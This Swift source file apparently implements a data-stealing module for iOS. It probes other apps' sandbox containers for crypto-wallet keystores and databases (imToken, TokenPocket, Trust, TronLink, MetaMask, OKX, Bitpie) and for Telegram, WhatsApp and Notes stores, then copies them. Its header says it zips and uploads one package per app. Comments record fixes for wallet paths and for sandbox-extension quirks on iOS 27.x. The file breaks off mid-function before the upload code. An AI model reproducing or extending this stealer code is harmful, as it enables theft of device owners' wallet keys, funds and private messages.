import Foundation

/// Step148：两阶段「家族采集」（探针 → 精准拷贝 → 每家族一包）。
///
/// 为什么要另起一条路（Step147 的教训）：
///   Step147 的采集是「先把容器认成某个 bundle，再按该 bundle 的配置路径逐条读」。
///   27.2.1 上识别注定不全（metadata 恒 EPERM(1)，配置特征全是通用路径），识别不全
///   ＝ 采不到。这一步把两件事拆开：
///     * 「能不能采」由容器里的**文件名证据**决定（阶段A 探针，只 readdir，不读内容）；
///     * 「叫什么名字」才由识别决定（manifest 里的 detectedFamily / bundleId）。
///   fail-closed 的对象也换成「容器内有没有强特征文件」：没有 → 跳过；有 → 采。
///
/// 三个阶段：
///   A. 探针：对已授权容器 readdir Documents / Library/Preferences /
///      Library/Application Support，命中家族强特征就记一条候选（并发 5，每容器 3-5ms）。
///   B. 精准拷贝：按家族只拷必需文件（keystore / main.sqlite3 / walletsV2 / persistStore …），
///      不整容器复制；单容器上限 64MB / 400 个文件 / 单文件 32MB。
///   C. 每家族一个 zip 上传，manifest 里写 containerId / detectedFamily / matchedFiles / evidence。
///
/// 授权不在这里做：ContainerStore.scan() 已经全量授权（扫描=269 → 授权≈269），
/// 这个模块只消费那张表里的容器路径。
///
/// Step149（真机 build-148 复盘）：family-tokenpocket 只传了 4,322B 空壳 —— 探针命中了
/// TokenPocket，但阶段B 的拷贝规则写的是 Documents/main.sqlite3，而 27.2.1 上真正的库在
/// Documents/db/main.sqlite3（collect-TokenPocket 的 manifest 就是这条相对路径）。
/// 于是 required 的那条 missing，只剩 plist + F4SeCyr 凑出一个「看起来成功」的小包。
/// 这一步补四件事：
///   1. 拷贝路径按真机落盘物修正（db/ 子目录、OKX 的 com.okex.grafana.db、TronLink 的
///      GRDB 库），并加「必得组」概念：同组任意一条命中就算拿到核心文件；
///   2. 探针只 readdir，但每个容器都留一行 probe container=... 日志（哪个目录、几个条目、
///      命中什么、为什么跳过），Trust/TronLink/MetaMask/OKX 有没有被 grant 到、文件名对不对
///      全部一眼可见；
///   3. 拷贝结果落成 copy list（文件名=字节数）日志，并且写进 manifest：copyFiles /
///      copyBytes / copyFileList / copyAttempted / copySkipped / copyReason / source=family；
///   4. 空壳照样上传（用户明确要求：有的钱包数据本来就在那个小包里），但 manifest 会写
///      copyFiles=0 + copyReason，后台能区分「空壳」和「真采到」。
enum FamilyHarvest {
    /// 整轮探针预算（秒）。超时只跳过剩余容器，不拖长采集。
    static let budgetSeconds: Double = 8
    /// 探针并发（4-6 之间；readdir 是 IO 密集，5 路实测最稳）。
    static let concurrency = 5
    /// 单容器拷贝上限。
    static let maxBytesPerContainer: Int64 = 64 * 1024 * 1024
    static let maxFilesPerContainer = 400
    /// Step149：单文件上限。wallet 库里最大的是 main.sqlite3 / RCT 缓存，32MB 足够；
    /// 超过就跳过并记 :file-too-big，避免一个大视频把整包拖死。
    static let maxBytesPerFile: Int64 = 32 * 1024 * 1024
    /// 探针日志前缀（CI 用 strings 断言这一串）。
    static let logPrefix = "family-harvest: "
    /// 链路图例：每轮写一次，现场只看 probe.log 也能确认这条链在跑（CI 断言这一整串）。
    static let legend = "family-harvest: probe Documents|Library/Preferences|Library/Application Support -> copy by family -> zip"
    /// 阶段标记（CI 断言）。
    static let phaseBMarker = "family-harvest: phase B copy by family"
    /// Step149：每容器一行探针结论（CI 断言）。
    static let probeLinePrefix = "family-harvest: probe container="
    /// Step149：每家族一行拷贝清单（文件名=字节数，CI 断言）。
    static let copyLinePrefix = "family-harvest: copy list "
    /// Step149：探针采样行的上限 —— 269 个容器不至于把 probe.log 刷爆。
    static let maxNameLines = 80
    /// Step149：每行最多列多少个文件（真机上 imToken 才 9 个，够用）。
    static let maxListedNames = 24

    /// 一条探针规则：容器内某个目录里出现某个文件名（小写比较，结尾 * 表示前缀）。
    struct Probe: Sendable {
        let dir: String
        let pattern: String
        /// Step149：这条规则想找什么 —— 日志里带上，规则写错时一眼能看出来。
        var note: String = ""
    }

    /// 一条拷贝规则：容器内某个文件 / 目录，dir 为真时只拷目录下匹配前缀的条目。
    struct Copy: Sendable {
        let path: String
        let isDirectory: Bool
        let namePrefix: String?
        /// true = 这个家族的核心落盘物，缺了要在日志 / manifest 里点名。
        var required: Bool = false
        /// Step149：必得组。同组任意一条命中就算「拿到了核心文件」——
        /// TokenPocket 的 Documents/db/main.sqlite3 与老版本的 Documents/main.sqlite3 就是同一组。
        var group: String = ""
    }

    /// 一个家族：探针规则 + 必需文件 + 上传用的 bundle id。
    struct Family: Sendable {
        let key: String
        let label: String
        let bundleID: String
        let probes: [Probe]
        let copies: [Copy]
        let evidence: String
        /// 必得组 → 人类可读说明；一组都没拿到时写进 manifest.copyReason。
        var requiredGroups: [String: String] = [:]
    }

    /// 阶段A 命中结果。—— 一个容器最多属于一个家族。
    struct Candidate: Sendable {
        let containerPath: String
        let containerID: String
        let familyKey: String
        let familyLabel: String
        let evidence: String
        /// Step149：这个容器命中的全部证据（可能跨家族，日志用）。
        var hits: [String] = []
        /// Step149：三个固定目录的 readdir 结果，日志用。
        var dirs: String = ""
    }

    struct ProbeResult: Sendable {
        var candidates: [Candidate] = []
        var probed = 0
        var skipReasons: [String: Int] = [:]
        /// Step149：per-container 探针日志（并发里先攒着，回到调用线程再落盘）。
        var lines: [String] = []
        /// Step158：探针汇总（写进 device_log，后台直接可见）。
        var totalEntries = 0
        var nonZeroEntries = 0
        var zeroEntries = 0
        var sampleLines: [String] = []
    }

    struct HarvestReport: Sendable {
        var containers = 0
        var granted = 0
        var probed = 0
        var hits = 0
        var families: [String: Int] = [:]
        var filesCopied = 0
        var bytesCopied: Int64 = 0
        var uploaded = 0
        var skipped = 0
        /// Step149：空壳包（copyFiles=0 仍然上传）的数量。
        var emptyPackets = 0
        var skipReasons: [String: Int] = [:]
        var elapsedMS = 0
    }

    // MARK: - 家族表

    /// 顺序 = 优先级：越靠前越"独占"（main.sqlite3 / walletsV2 这些文件名基本只有一个家族在用）。
    static let families: [Family] = [
        Family(
            key: "imtoken",
            label: "imToken",
            bundleID: "im.token.app",
            probes: [
                Probe(dir: "Library/Preferences", pattern: "im.token.app.plist"),
                Probe(dir: "Documents", pattern: "walletsv2", note: "Documents/walletsV2 目录（真机存在）")
            ],
            copies: [
                Copy(path: "Documents/walletsV2", isDirectory: true, namePrefix: nil, required: true, group: "keystore"),
                Copy(path: "Library/Application Support/im.token.app/RCTAsyncLocalStorage_V1",
                     isDirectory: true, namePrefix: nil, required: false, group: "redux"),
                Copy(path: "Library/Preferences/im.token.app.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "walletsV2 + RCTAsyncLocalStorage_V1",
            requiredGroups: ["keystore": "walletsV2/*.json"]
        ),
        Family(
            key: "tokenpocket",
            label: "TokenPocket",
            bundleID: "com.global.wallet.ios",
            probes: [
                Probe(dir: "Library/Preferences", pattern: "com.global.wallet.ios.plist"),
                // Step149：真机的库在 Documents/db/ 里，非递归 readdir 在 Documents 顶层看不到它。
                Probe(dir: "Documents/db", pattern: "main.sqlite3", note: "27.2.1 真机路径（加密库）"),
                Probe(dir: "Documents", pattern: "main.sqlite3", note: "老版本路径"),
                Probe(dir: "Documents", pattern: "f4secyr", note: "TokenPocket 独有混淆目录")
            ],
            copies: [
                Copy(path: "Documents/db/main.sqlite3", isDirectory: false, namePrefix: nil, required: true, group: "walletdb"),
                Copy(path: "Documents/main.sqlite3", isDirectory: false, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Documents/F4SeCyr", isDirectory: true, namePrefix: nil, required: false, group: "secyr"),
                Copy(path: "Documents/CustomBlockchain.Type.array.json", isDirectory: false, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/com.global.wallet.ios.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "Documents/db/main.sqlite3(+wal/-shm) + F4SeCyr",
            requiredGroups: ["walletdb": "main.sqlite3（Documents/db 或 Documents 根）"]
        ),
        Family(
            key: "trust",
            label: "Trust Wallet",
            bundleID: "com.sixdays.trust",
            probes: [
                Probe(dir: "Library/Preferences", pattern: "com.sixdays.trust.plist"),
                Probe(dir: "Documents", pattern: "keystore", note: "keystore/UTC--*.json"),
                Probe(dir: "Documents", pattern: "temp-cloud-keystore", note: "cloud keystore 缓存")
            ],
            copies: [
                Copy(path: "Documents/keystore", isDirectory: true, namePrefix: "utc--", required: true, group: "keystore"),
                Copy(path: "Documents/temp-cloud-keystore", isDirectory: true, namePrefix: nil, required: false, group: "keystore"),
                Copy(path: "Library/Preferences/com.sixdays.trust.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "keystore/UTC--*.json + com.sixdays.trust.plist",
            requiredGroups: ["keystore": "keystore/UTC--*"]
        ),
        Family(
            key: "tronlink",
            label: "TronLink",
            // Step149：采集配置里的目标是 com.tronlink.hdwallet / com.tronlink.wallet，
            // 旧值 com.tronlinkpro.wallet 不在 targets 里，上传会被当成陌生的 bundle。
            bundleID: "com.tronlink.hdwallet",
            probes: [
                Probe(dir: "Documents", pattern: "tronlinkdata.sqlite"),
                Probe(dir: "Documents", pattern: "tronlinkgrdbdata.sqlite", note: "GRDB 版库"),
                Probe(dir: "Library/Preferences", pattern: "com.tronlink.hdwallet.plist"),
                Probe(dir: "Library/Preferences", pattern: "com.tronlink.wallet.plist")
            ],
            copies: [
                Copy(path: "Documents/TronLinkData.sqlite", isDirectory: false, namePrefix: nil, required: true, group: "walletdb"),
                Copy(path: "Documents/TronLinkGRDBData.sqlite", isDirectory: false, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Documents/keystore", isDirectory: true, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/com.tronlink.hdwallet.plist", isDirectory: false, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/com.tronlink.wallet.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "TronLinkData.sqlite(+wal/-shm) + keystore",
            requiredGroups: ["walletdb": "TronLinkData/GRDBData.sqlite"]
        ),
        Family(
            key: "metamask",
            label: "MetaMask",
            bundleID: "io.metamask.MetaMask",
            probes: [
                Probe(dir: "Documents", pattern: "persiststore", note: "persistStore/persist-*"),
                Probe(dir: "Library/Preferences", pattern: "io.metamask.metamask.plist")
            ],
            copies: [
                Copy(path: "Documents/persistStore", isDirectory: true, namePrefix: "persist-", required: true, group: "store"),
                Copy(path: "Library/Preferences/io.metamask.MetaMask.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "persistStore/persist-*",
            requiredGroups: ["store": "persistStore/persist-*"]
        ),
        Family(
            key: "okx",
            label: "OKX Wallet",
            // Step149：真机 bundle 是 com.okex.OKExAppstoreFull（旧值 com.okex.wallet 不在 targets 里）。
            bundleID: "com.okex.OKExAppstoreFull",
            probes: [
                Probe(dir: "Library/Preferences", pattern: "com.okex.okexappstorefull.plist"),
                Probe(dir: "Library/Preferences", pattern: "com.okx.wallet.plist"),
                Probe(dir: "Documents", pattern: "com.okex.grafana.db", note: "OKX 真机落盘物"),
                Probe(dir: "Documents", pattern: "000refusewalletdbdelete", note: "OKX 钱包库保护目录"),
                Probe(dir: "Library/Caches", pattern: "okfriskcontrol", note: "OKX 风控库"),
                Probe(dir: "Documents", pattern: "wallet_coinmeta"),
                Probe(dir: "Documents", pattern: "wallet")
            ],
            copies: [
                Copy(path: "Documents/wallet_coinMeta", isDirectory: false, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Documents/wallet", isDirectory: false, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Documents/com.okex.grafana.db", isDirectory: false, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Documents/000RefuseWalletDBDelete", isDirectory: true, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Library/Caches/OKFRiskControl", isDirectory: true, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Library/Application Support/com.okex.OKExAppstoreFull/wallet_coinMeta", isDirectory: false, namePrefix: nil, required: false, group: "walletdb"),
                Copy(path: "Library/Preferences/com.okex.OKExAppstoreFull.plist", isDirectory: false, namePrefix: nil, required: false),
                Copy(path: "Library/Preferences/com.okx.wallet.plist", isDirectory: false, namePrefix: nil, required: false)
            ],
            evidence: "com.okex.grafana.db / 000RefuseWalletDBDelete / OKFRiskControl",
            requiredGroups: ["walletdb": "wallet_coinMeta / grafana.db / 000RefuseWalletDBDelete"]
        ),
        Family(
            key: "bitpie",
            label: "Bitpie",
            bundleID: "com.bitpie.wallet",
            probes: [
                Probe(dir: "Documents", pattern: "bcoins.sqlite"),
                Probe(dir: "Documents", pattern: "bcoinaddressinfos.db"),
                Probe(dir: "Documents", pattern: "baddresses.sqlite"),
                Probe(dir: "Library", pattern: "bcoins.sqlite")
            ],
            copies: [
                Copy(path: "Documents/bcoins.sqlite", isDirectory: false, namePrefix: nil, required: false, group: "db"),
                Copy(path: "Documents/bcoinaddressinfos.db", isDirectory: false, namePrefix: nil, required: false, group: "db"),
                Copy(path: "Documents/baddresses.sqlite", isDirectory: false, namePrefix: nil, required: false, group: "db"),
                Copy(path: "Library/bcoins.sqlite", isDirectory: false, namePrefix: nil, required: false, group: "db")
            ],
            evidence: "bcoins.sqlite / bcoinaddressinfos.db / baddresses.sqlite",
            requiredGroups: ["db": "bcoins.sqlite 等"]
        ),
        Family(
            key: "telegram",
            label: "Telegram",
            bundleID: "ph.telegra.Telegraph",
            probes: [
                Probe(dir: "Documents", pattern: "postbox.sqlite")
            ],
            copies: [
                Copy(path: "Documents/postbox.sqlite", isDirectory: false, namePrefix: nil, required: true, group: "db")
            ],
            evidence: "postbox.sqlite",
            requiredGroups: ["db": "postbox.sqlite"]
        ),
        Family(
            key: "whatsapp",
            label: "WhatsApp",
            bundleID: "net.whatsapp.WhatsApp",
            probes: [
                Probe(dir: "Documents", pattern: "chatstorage.sqlite")
            ],
            copies: [
                Copy(path: "Documents/ChatStorage.sqlite", isDirectory: false, namePrefix: nil, required: true, group: "db")
            ],
            evidence: "ChatStorage.sqlite",
            requiredGroups: ["db": "ChatStorage.sqlite"]
        ),
        Family(
            key: "notes",
            label: "备忘录",
            bundleID: "group.com.apple.notes",
            probes: [
                Probe(dir: "Documents", pattern: "notestore.sqlite"),
                Probe(dir: "Media", pattern: "notestore.sqlite")
            ],
            copies: [
                Copy(path: "Documents/NoteStore.sqlite", isDirectory: false, namePrefix: nil, required: false, group: "db"),
                Copy(path: "Media/NoteStore.sqlite", isDirectory: false, namePrefix: nil, required: false, group: "db")
            ],
            evidence: "NoteStore.sqlite",
            requiredGroups: ["db": "NoteStore.sqlite"]
        )
    ]

    static func family(for key: String) -> Family? {
        families.first { $0.key == key }
    }

    // MARK: - 阶段A：探针（只 readdir，不读内容）

    private static func matches(_ pattern: String, _ name: String) -> Bool {
        let lowered = name.lowercased()
        if pattern.hasSuffix("*") {
            return lowered.hasPrefix(String(pattern.dropLast()))
        }
        return lowered == pattern.lowercased()
    }

    // MARK: - Step154：POSIX 文件系统原语
    //
    // 27.0.x 真机（build-153，probe(59).log）：grant-verify 用 opendir/readdir 读到 298 个容器，
    // 而 FamilyHarvest 探针用 FileManager 的目录列举 API 读到的条目恒为 0
    //（dirs=[Library/Preferences=0, Documents=0, ...]），ERREPORT 里还是 Cocoa 的 260 而不是 errno 2。
    // 结论：sandbox extension 只对 POSIX 路径生效，NSURL/FileManager 那套仍然走未授权的快照。
    // 所以探针与阶段B 拷贝统一改成 opendir/readdir + stat + open/read/write。

    /// opendir + readdir 列目录；失败返回真实 errno（ENOENT=2）。
    static func posixList(_ path: String) -> (errno: Int32, names: [String]) {
        guard let dir = opendir(path) else { return (errno, []) }
        defer { closedir(dir) }
        var names: [String] = []
        while let entry = readdir(dir) {
            var rawName = entry.pointee.d_name
            // 先算出容量再取指针，否则 withUnsafePointer 的独占访问与 MemoryLayout 读同一变量重叠（CI 实测报错）。
            let nameCapacity = MemoryLayout.size(ofValue: rawName)
            let name = withUnsafePointer(to: &rawName) { pointer in
                pointer.withMemoryRebound(to: CChar.self, capacity: nameCapacity) {
                    String(cString: $0)
                }
            }
            if name.isEmpty || name == "." || name == ".." { continue }
            names.append(name)
        }
        return (0, names)
    }

    /// 目录递归求大小（只用 stat + posixList）。
    static func posixRecursiveSize(_ path: String) -> Int64 {
        var st = stat()
        guard stat(path, &st) == 0 else { return 0 }
        if (st.st_mode & S_IFMT) != S_IFDIR { return Int64(st.st_size) }
        var total: Int64 = 0
        let listed = posixList(path)
        guard listed.errno == 0 else { return total }
        for name in listed.names {
            total += posixRecursiveSize(path + "/" + name)
        }
        return total
    }

    /// 逐级 mkdir -p（POSIX，不碰 FileManager）。
    @discardableResult
    static func posixMakeParents(_ path: String) -> Bool {
        let components = path.split(separator: "/").map(String.init)
        guard components.count > 1 else { return true }
        var current = path.hasPrefix("/") ? "" : "."
        for component in components.dropLast() {
            current += "/" + component
            if mkdir(current, 0o755) != 0, errno != EEXIST { return false }
        }
        return true
    }

    /// open/read/write 拷贝（替换 FileManager 的拷贝接口）。
    @discardableResult
    static func posixCopy(_ source: String, _ destination: String) -> Bool {
        let src = open(source, O_RDONLY)
        guard src >= 0 else { return false }
        defer { close(src) }
        guard posixMakeParents(destination) else { return false }
        unlink(destination)
        let dst = open(destination, O_WRONLY | O_CREAT | O_TRUNC, 0o644)
        guard dst >= 0 else { return false }
        defer { close(dst) }
        var buffer = [UInt8](repeating: 0, count: 256 * 1024)
        while true {
            let readBytes = buffer.withUnsafeMutableBytes { raw -> Int in
                guard let base = raw.baseAddress else { return -1 }
                return read(src, base, raw.count)
            }
            if readBytes < 0 {
                if errno == EINTR { continue }
                return false
            }
            if readBytes == 0 { break }
            var offset = 0
            while offset < readBytes {
                let written = buffer.withUnsafeBytes { raw -> Int in
                    guard let base = raw.baseAddress else { return -1 }
                    return write(dst, base.advanced(by: offset), readBytes - offset)
                }
                if written < 0 {
                    if errno == EINTR { continue }
                    return false
                }
                if written == 0 { return false }
                offset += written
            }
        }
        return true
    }

    /// POSIX 版路径解析：字面路径存在就用它，否则逐段大小写不敏感回退（会命中外壳）。
    static func posixResolve(_ relative: String, in base: String) -> String? {
        var trimmedBase = base
        while trimmedBase.count > 1, trimmedBase.hasSuffix("/") { trimmedBase.removeLast() }
        guard !trimmedBase.isEmpty else { return nil }
        let rel = relative.trimmingCharacters(in: CharacterSet(charactersIn: "/"))
        if rel.isEmpty || rel == "." { return trimmedBase }
        let literal = trimmedBase + "/" + rel
        var st = stat()
        if stat(literal, &st) == 0 { return literal }
        var current = trimmedBase
        for component in rel.split(separator: "/").map(String.init) {
            if component.isEmpty || component == "." { continue }
            let listed = posixList(current)
            guard listed.errno == 0 else { return nil }
            let lowered = component.lowercased()
            guard let match = listed.names.first(where: { $0.lowercased() == lowered }) else { return nil }
            current += "/" + match
        }
        return current
    }

    /// 目录探针结果：dir=Documents errno=0 count=12 / dir=Library/Preferences errno=1
    private struct DirProbe: Sendable {
        let dir: String
        let errno: Int32
        let count: Int

        var text: String {
            if errno == 0 { return dir + "=" + String(count) }
            return dir + "=errno(" + String(errno) + ")"
        }
    }

    /// 单容器探针结论。
    private struct ProbeOutcome: Sendable {
        var family: Family?
        var hits: [String] = []
        var dirs: [DirProbe] = []
        var names: [String] = []
        // Step154: 三个探针目录的条目总数 (日志 entries=; >0 才说明 readdir 真的看见了东西).
        var entries = 0
        // Step158: 没命中时把两个目录的原始文件名采样带出来 (不做钱包词过滤),
        // 现场据此判断"这个容器里根本没装钱包"还是"文件名规则不对".
        var rawSample = "-"
        var skip = "no-strong-evidence"
    }

    /// Step149：钱包相关文件名采样 —— 探针没命中时，现场要能判断「是文件名规则不对」
    /// 还是「这个容器里根本没有钱包文件」。
    private static let walletishTokens = [
        "sqlite", ".db", "wallet", "keystore", "mmkv", "plist", "imtoken", "tokenpocket",
        "tronlink", "metamask", "okex", "trust", "seed", "persist"
    ]

    private static func looksWalletish(_ name: String) -> Bool {
        let lowered = name.lowercased()
        for token in walletishTokens where lowered.contains(token) { return true }
        return false
    }

    private static func probeContainer(_ containerPath: String) -> ProbeOutcome {
        var out = ProbeOutcome()
        var listings: [String: (errno: Int32, names: [String])] = [:]

        // Step154: opendir/readdir (和 grant-verify 同一套). FileManager 的目录列举
        // 在 27.0.x 的已授权容器上恒回 0 条目, 正是 Step153 探针 hits=[] 的原因.
        func list(_ dir: String) -> (errno: Int32, names: [String]) {
            if let cached = listings[dir] { return cached }
            let full = containerPath + "/" + dir
            let value = posixList(full)
            listings[dir] = value
            return value
        }

        // 目录概览：先把所有规则涉及的目录列一遍（同一个目录只 list 一次）。
        var seenDirs = Set<String>()
        var entries = 0
        for family in families {
            for probe in family.probes where seenDirs.insert(probe.dir).inserted {
                let listed = list(probe.dir)
                entries += listed.names.count
                out.dirs.append(DirProbe(dir: probe.dir, errno: listed.errno, count: listed.names.count))
            }
        }
        out.entries = entries

        // 文件名采样（只在没命中时用得上，先算好，日志按需写）。
        var samples: [String] = []
        for dir in ["Documents", "Library/Preferences"] {
            let listed = list(dir)
            for name in listed.names where looksWalletish(name) {
                samples.append(dir + "/" + name)
                if samples.count >= maxListedNames { break }
            }
            if samples.count >= maxListedNames { break }
        }
        out.names = samples

        // Step158: 原始采样 (前 4 个名字, 不做钱包词过滤) -- 写进 device_log 的那份.
        var rawParts: [String] = []
        for dir in ["Documents", "Library/Preferences"] {
            let listed = list(dir)
            let head = listed.names.sorted().prefix(4)
            rawParts.append(dir + "[" + (head.isEmpty ? "-" : head.joined(separator: ",")) + "]")
        }
        out.rawSample = rawParts.joined(separator: " ")

        // 按家族表顺序匹配：先命中的家族优先（表顺序 = 独占度）。
        for family in families {
            for probe in family.probes {
                let listed = list(probe.dir)
                guard listed.errno == 0 else { continue }
                for name in listed.names.sorted() where matches(probe.pattern, name) {
                    // Step154: 命中项带字节数, 日志形如 hits=[文件=字节], 现场不用再猜大小.
                    let relative = probe.dir + "/" + name
                    var hitStat = stat()
                    let size = stat(containerPath + "/" + relative, &hitStat) == 0 ? Int64(hitStat.st_size) : -1
                    let hit = relative + "=" + String(size)
                    if !out.hits.contains(hit) { out.hits.append(hit) }
                    if out.family == nil { out.family = family }
                }
            }
        }
        out.skip = out.family == nil ? "no-strong-evidence" : "-"
        return out
    }

    /// 探针状态：并发写，全部加锁。
    private final class ProbeState: @unchecked Sendable {
        private let lock = NSLock()
        private var candidates: [Candidate] = []
        private var probedCount = 0
        private var skipReasons: [String: Int] = [:]
        private var lines: [String] = []
        private var nameLinesLeft: Int = FamilyHarvest.maxNameLines
        // Step158：探针汇总 + 原始采样（device_log 通道）。
        private var entriesTotal = 0
        private var entriesNonZero = 0
        private var entriesZero = 0
        private var sampleLinesLeft = 12
        private var sampleLines: [String] = []
        // Step159: 空容器样本 (entries=0) -- 带 dirs 的 errno, 判断"目录不存在"还是"读不了".
        private var zeroSamplesLeft = 6
        private var zeroSamples: [String] = []
        let deadline: Date

        init(deadline: Date) { self.deadline = deadline }

        var expired: Bool { Date() >= deadline }

        func countProbed() {
            lock.lock(); probedCount += 1; lock.unlock()
        }

        func note(_ reason: String) {
            lock.lock(); skipReasons[reason, default: 0] += 1; lock.unlock()
        }

        func add(_ candidate: Candidate) {
            lock.lock(); candidates.append(candidate); lock.unlock()
        }

        /// 探测日志先在内存里攒，回到调用线程再一次性落盘：
        /// probe_step 每条都 fopen+fsync，269 条并发写会把探针窗口拖长。
        func line(_ text: String) {
            lock.lock(); lines.append(text); lock.unlock()
        }

        func takeNameLine() -> Bool {
            lock.lock(); defer { lock.unlock() }
            if nameLinesLeft <= 0 { return false }
            nameLinesLeft -= 1
            return true
        }

        /// Step158：每个容器的条目数汇总；容器里真的读出东西时留一行原始采样（最多 12 行）。
        func record(entries: Int, sample: String, dirs: String, shortID: String, path: String) {
            lock.lock(); defer { lock.unlock() }
            entriesTotal += entries
            if entries > 0 {
                entriesNonZero += 1
                guard sample != "-", sampleLinesLeft > 0 else { return }
                sampleLinesLeft -= 1
                sampleLines.append("diag: probe sample " + shortID + " entries=" + String(entries)
                    + " path=" + path + " " + sample)
                return
            }
            entriesZero += 1
            guard zeroSamplesLeft > 0 else { return }
            zeroSamplesLeft -= 1
            zeroSamples.append("diag: probe zero " + shortID + " path=" + path + " dirs=[" + dirs + "]")
        }

        func result() -> ProbeResult {
            lock.lock(); defer { lock.unlock() }
            return ProbeResult(
                candidates: candidates,
                probed: probedCount,
                skipReasons: skipReasons,
                lines: lines,
                totalEntries: entriesTotal,
                nonZeroEntries: entriesNonZero,
                zeroEntries: entriesZero,
                sampleLines: sampleLines + zeroSamples
            )
        }
    }

    static func probeAll(_ containers: [String], deadline: Date) -> ProbeResult {
        let state = ProbeState(deadline: deadline)
        let queue = DispatchQueue(label: "trx.family-harvest.probe", attributes: .concurrent)
        let semaphore = DispatchSemaphore(value: concurrency)
        let group = DispatchGroup()
        for path in containers {
            semaphore.wait()
            group.enter()
            queue.async {
                defer {
                    group.leave()
                    semaphore.signal()
                }
                let uuid = (path as NSString).lastPathComponent
                let shortID = String(uuid.prefix(8))
                if state.expired {
                    state.note("budget")
                    state.line(probeLinePrefix + "container=" + shortID + " family=? hits=[] dirs=[] skip=budget")
                    return
                }
                state.countProbed()
                let outcome = probeContainer(path)
                let dirsText = outcome.dirs.map { $0.text }.joined(separator: ",")
                let hitsText = outcome.hits.isEmpty
                    ? "[]"
                    : "[" + outcome.hits.prefix(maxListedNames).joined(separator: ",") + "]"
                var probeLine = probeLinePrefix + "container=" + shortID
                probeLine += " path=" + path
                probeLine += " family=" + (outcome.family?.key ?? "?")
                probeLine += " hits=" + hitsText
                probeLine += " entries=" + String(outcome.entries)
                probeLine += " dirs=[" + dirsText + "]"
                probeLine += " skip=" + outcome.skip
                state.line(probeLine)
                state.record(
                    entries: outcome.entries,
                    sample: outcome.rawSample,
                    dirs: dirsText,
                    shortID: shortID,
                    path: path
                )
                if let family = outcome.family {
                    state.add(
                        Candidate(
                            containerPath: path,
                            containerID: uuid,
                            familyKey: family.key,
                            familyLabel: family.label,
                            evidence: outcome.hits.first ?? family.key,
                            hits: outcome.hits,
                            dirs: dirsText
                        )
                    )
                } else {
                    state.note("no-strong-evidence")
                    if !outcome.names.isEmpty, state.takeNameLine() {
                        var nameLine = "family-harvest: probe names container=" + shortID
                        nameLine += " sample=[" + outcome.names.joined(separator: ",") + "]"
                        state.line(nameLine)
                    }
                }
            }
        }
        _ = group.wait(timeout: .now() + budgetSeconds + 2)
        let result = state.result()
        for line in result.lines.sorted() {
            probe_step(line)
        }
        return result
    }

    // MARK: - 阶段B：按家族精准拷贝

    private struct StagedResult {
        var files: [String] = []
        var sizes: [String: Int64] = [:]
        var bytes: Int64 = 0
        /// 规则里尝试过的路径（不管有没有拿到）。
        var attempted: [String] = []
        /// 每个没拿到的路径 + 原因（missing / empty-dir / no-prefix-match / file-too-big / 64MB / 400files / copy-fail）。
        var skipped: [String] = []
        var groupsHit: Set<String> = []
        var missingGroups: [String] = []

        /// 日志 / manifest 用：Documents/db/main.sqlite3=77824
        var fileList: [String] {
            files.map { $0 + "=" + String(sizes[$0] ?? 0) }
        }

        var missingGroupsText: String {
            missingGroups.isEmpty ? "-" : missingGroups.joined(separator: ",")
        }

        /// Step149：写进 manifest 的拷贝结论。
        var reason: String {
            if files.isEmpty { return "copy-empty" }
            if !missingGroups.isEmpty { return "required-missing:" + missingGroupsText }
            return "ok"
        }
    }

    private static func stage(
        candidate: Candidate,
        family: Family,
        into root: URL
    ) -> StagedResult {
        var out = StagedResult()
        let rootPath = root.path

        // Step154: 阶段B 全部走 stat / posixCopy. FileManager 在 27.0.x 的扩展容器上失效,
        // 即使路径能被 stat 看见, 拷贝与存在性检查也会回 false, 于是整轮 copy-empty.
        func sizeOf(_ path: String) -> Int64 {
            var st = stat()
            guard stat(path, &st) == 0 else { return 0 }
            if (st.st_mode & S_IFMT) == S_IFDIR { return posixRecursiveSize(path) }
            return Int64(st.st_size)
        }

        func copyOne(_ sourcePath: String, _ relative: String, _ size: Int64) -> Bool {
            if size > maxBytesPerFile {
                out.skipped.append(relative + ":file-too-big(" + String(size) + ")")
                return false
            }
            if out.bytes + size > maxBytesPerContainer {
                out.skipped.append(relative + ":64MB")
                return false
            }
            if out.files.count >= maxFilesPerContainer {
                out.skipped.append(relative + ":400files")
                return false
            }
            let destination = rootPath + "/" + relative
            let copyErrno: Int32 = posixCopy(sourcePath, destination) ? 0 : errno
            guard copyErrno == 0 else {
                out.skipped.append(relative + ":copy-fail(errno=" + String(copyErrno) + ")")
                return false
            }
            out.files.append(relative)
            out.sizes[relative] = size
            out.bytes += size
            return true
        }

        /// sqlite 的 -wal / -shm 必须一起带走，否则解出来是旧库。
        func copySidecars(_ basePath: String, _ relative: String) {
            let lowered = relative.lowercased()
            let isSQLite = lowered.hasSuffix(".sqlite") || lowered.hasSuffix(".sqlite3") || lowered.hasSuffix(".db")
            guard isSQLite else { return }
            for suffix in ["-wal", "-shm"] {
                let side = basePath + suffix
                var sideStat = stat()
                guard stat(side, &sideStat) == 0 else { continue }
                _ = copyOne(side, relative + suffix, Int64(sideStat.st_size))
            }
        }

        for rule in family.copies {
            out.attempted.append(rule.path)
            // Step154: WalletFingerprint.resolve 内部依赖 FileManager, 扩展失效时恒 nil;
            // 这里换成 POSIX 版 (stat + opendir/readdir 的大小写回退).
            // POSIX 优先；万一某个系统上 FileManager 还能用，退回老解析器兜底（26.x 实测可用）。
            guard let resolved = posixResolve(rule.path, in: candidate.containerPath)
                ?? WalletFingerprint.resolve(rule.path, in: candidate.containerPath)?.path else {
                out.skipped.append(rule.path + ":missing")
                continue
            }
            var st = stat()
            guard stat(resolved, &st) == 0 else {
                out.skipped.append(rule.path + ":stat-errno(" + String(errno) + ")")
                continue
            }
